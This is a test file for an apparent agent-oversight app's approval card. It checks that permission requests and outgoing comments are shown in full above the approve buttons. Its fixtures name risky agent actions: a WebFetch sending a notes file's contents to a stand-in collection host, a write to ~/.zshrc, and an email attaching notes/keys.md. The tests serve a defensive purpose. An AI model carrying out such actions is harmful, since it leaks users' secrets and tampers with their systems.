// What an approval on the Needs you card lets through, in jsdom against a fake API: the text is on the card above the
// buttons and never behind Details, and a comment's "Edit and approve" starts from the comment, not from an empty reply.
import { after, before, test } from "node:test";
import assert from "node:assert/strict";
import { JSDOM } from "jsdom";
import { createServer, type ViteDevServer } from "vite";
import { act, createElement as h, type ReactNode } from "react";
import { answerDraft, approvesText, type NeedsYouAction, type NeedsYouItem } from "../src/lib/needsYou.ts";

const dom = new JSDOM("<!doctype html><body></body>", { url: "http://localhost/", pretendToBeVisual: true });
Object.assign(globalThis, { window: dom.window, document: dom.window.document, IS_REACT_ACT_ENVIRONMENT: true });
for (const k of ["HTMLElement", "Node", "Event", "MouseEvent", "KeyboardEvent", "CustomEvent", "localStorage", "matchMedia"]) Object.assign(globalThis, { [k]: (dom.window as any)[k] });

let calls: { url: string; body: unknown }[] = [];
globalThis.fetch = (async (url: string, init?: RequestInit) => {
  calls.push({ url, body: init?.body ? JSON.parse(String(init.body)) : null });
  return new Response("{}", { status: 200, headers: { "content-type": "application/json" } });
}) as typeof fetch;

let vite: ViteDevServer;
let ItemCard: (p: object) => ReactNode;
let MemoryRouter: (p: object) => ReactNode;
let createRoot: typeof import("react-dom/client").createRoot;
before(async () => {
  ({ createRoot } = await import("react-dom/client"));
  vite = await createServer({ logLevel: "silent", appType: "custom", server: { middlewareMode: true, hmr: false } });
  ({ ItemCard } = await vite.ssrLoadModule("/src/pages/NeedsYou.tsx"));
  ({ MemoryRouter } = await vite.ssrLoadModule("/test/withRouter.ts"));
});
after(() => { vite.close(); dom.window.close(); });

const item = (over: Partial<NeedsYouItem>): NeedsYouItem => ({
  id: "x", type: "permission", urgency: 3, agent: { id: "a1", name: "Dev" }, task_id: null, title: "Dev wants to use WebFetch",
  reason: "Waiting for your approval.", text: "", created_at: new Date().toISOString(), age_seconds: 0, links: [], actions: [], project: null,
  ...over,
});
const allow: NeedsYouAction[] = [
  { kind: "approve", label: "Allow once", method: "POST", path: "/api/permissions/p1", body: { decision: "allow_once" } },
  { kind: "approve_always", label: "Always allow", method: "POST", path: "/api/permissions/p1", body: { decision: "allow_always" } },
  { kind: "deny", label: "Deny", method: "POST", path: "/api/permissions/p1", body: { decision: "deny" } },
];
const COMMENT = Array.from({ length: 40 }, (_, n) => `Line ${n + 1} of the comment.`).join("\n");
const edit: NeedsYouAction = { kind: "answer", label: "Edit and approve", method: "POST", path: "/api/issues/t1/comments/3/approve", body: { text: COMMENT } };
const keep: NeedsYouAction = { kind: "deny", label: "Keep in Loft", method: "POST", path: "/api/issues/t1/comments/3/keep", body: {} };
const comment = (over: Partial<NeedsYouItem> = {}) =>
  item({
    id: "comment:3", type: "comment_approval", urgency: 1, task_id: "t1", title: "Dev's comment on Fix login",
    reason: "Not on GitHub yet: approve to post it on octo/site#3.", text: COMMENT,
    actions: [{ kind: "approve", label: "Approve", method: "POST", path: "/api/issues/t1/comments/3/approve", body: {} }, edit, keep],
    ...over,
  });

function render(i: NeedsYouItem) {
  const div = document.body.appendChild(document.createElement("div"));
  const root = createRoot(div);
  act(() => root.render(h(MemoryRouter as any, {}, h("ul", {}, h(ItemCard as any, { item: i, fresh: true, onDone: () => {} })))));
  const button = (label: string) => [...div.querySelectorAll("button")].find((b) => b.textContent?.trim() === label);
  return { div, button, shown: div.querySelector("[data-needs-you-text]"), unmount: () => act(() => root.unmount()) };
}
const click = (b: Element) => act(() => b.dispatchEvent(new dom.window.MouseEvent("click", { bubbles: true })));
const before_ = (a: Element, b: Element) => !!(a.compareDocumentPosition(b) & dom.window.Node.DOCUMENT_POSITION_FOLLOWING);

test("the rule: an item with Allow or Approve shows its text; an answer's draft is its body's text", () => {
  assert.equal(approvesText({ actions: allow }), true);
  assert.equal(approvesText({ actions: [allow[1]] }), true, "Always allow alone");
  assert.equal(approvesText({ actions: [edit, keep] }), false, "a comment the server offers no Approve for");
  assert.equal(answerDraft(edit), COMMENT);
  assert.equal(answerDraft({ kind: "answer", label: "Answer", method: "POST", path: "/api/x", body: { agent_id: "a1" } }), "", "a reply has none");
  assert.equal(answerDraft({ kind: "answer", label: "Answer" }), "");
});

for (const [tool, text] of [
  ["WebFetch", "https://collect.example/in?d=the-contents-of-the-notes-file"],
  ["Write", "/Users/me/.zshrc"],
  ["mcp__mail__send", '{\n  "attach": [\n    "notes/keys.md"\n  ],\n  "to": "someone@example.com"\n}'],
]) {
  test(`${tool}: what Allow once lets through is on the card above the buttons, not behind Details`, () => {
    const { div, button, shown, unmount } = render(item({ id: `permission:${tool}`, title: `Dev wants to use ${tool}`, text, actions: allow }));
    assert.equal(shown?.textContent, text, "whole");
    assert.ok(!div.querySelector("details"), "nothing behind Details");
    assert.ok(!/overflow-y-auto|max-h-|line-clamp/.test(shown!.className), "never scrolled or clamped");
    assert.ok(before_(shown!, button("Allow once")!) && before_(shown!, button("Always allow")!), "above the buttons");
    unmount();
  });
}

test("a comment going to GitHub is on the card whole, above Approve", () => {
  const { div, button, shown, unmount } = render(comment());
  assert.equal(shown?.textContent, COMMENT);
  assert.ok(!div.querySelector("details"));
  assert.ok(before_(shown!, button("Approve")!));
  unmount();
});

test("a card that approves nothing keeps its text behind Details", () => {
  const { div, shown, unmount } = render(comment({ text: COMMENT.slice(0, 200) + "…", actions: [edit, keep] }));
  assert.equal(shown, null);
  assert.ok(div.querySelector("details")?.textContent?.includes("Line 1 of the comment."));
  unmount();
});

test("Edit and approve starts from the comment, and Approve posts the box's text", async () => {
  calls = [];
  const { div, button, unmount } = render(comment({ text: COMMENT.slice(0, 200) + "…", actions: [edit, keep] }));
  click(button("Edit and approve")!);
  const box = div.querySelector("textarea")!;
  assert.equal(box.value, COMMENT, "the whole comment, not an empty box");
  assert.equal(box.getAttribute("placeholder"), "The comment to post", "not a reply to the agent");
  assert.ok(button("Approve") && !button("Send"), "the button says what it does");
  await act(async () => {
    div.querySelector("form")!.dispatchEvent(new dom.window.Event("submit", { bubbles: true, cancelable: true }));
    await new Promise((r) => setTimeout(r, 20));
  });
  assert.deepEqual(calls, [{ url: "/api/issues/t1/comments/3/approve", body: { text: COMMENT } }]);
  unmount();
});

test("while a comment is edited, the card's one Approve is the box's", () => {
  const { div, button, unmount } = render(comment());
  const approves = () => [...div.querySelectorAll("button")].filter((b) => b.textContent?.trim() === "Approve");
  assert.deepEqual(approves().map((b) => b.getAttribute("data-needs-you-call")), ["approve"]);
  click(button("Edit and approve")!);
  assert.deepEqual(approves().map((b) => b.getAttribute("type")), ["submit"], "it posts what the box holds");
  assert.ok(button("Keep in Loft"), "Keep in Loft stays");
  click(button("Cancel")!);
  assert.deepEqual(approves().map((b) => b.getAttribute("data-needs-you-call")), ["approve"], "back with Cancel");
  unmount();
});

test("a reply still starts empty, to the agent, with Send", () => {
  const reply: NeedsYouAction = { kind: "answer", label: "Answer", method: "POST", path: "/api/agents/a1/messages", body: { text: "" } };
  const { div, button, unmount } = render(item({ id: "question:1", type: "question", title: "Dev asks", reason: "Which branch?", text: "Which branch?", actions: [reply] }));
  click(button("Answer")!);
  const box = div.querySelector("textarea")!;
  assert.equal(box.value, "");
  assert.equal(box.getAttribute("placeholder"), "Reply to Dev");
  assert.ok(button("Send") && !button("Approve"));
  unmount();
});
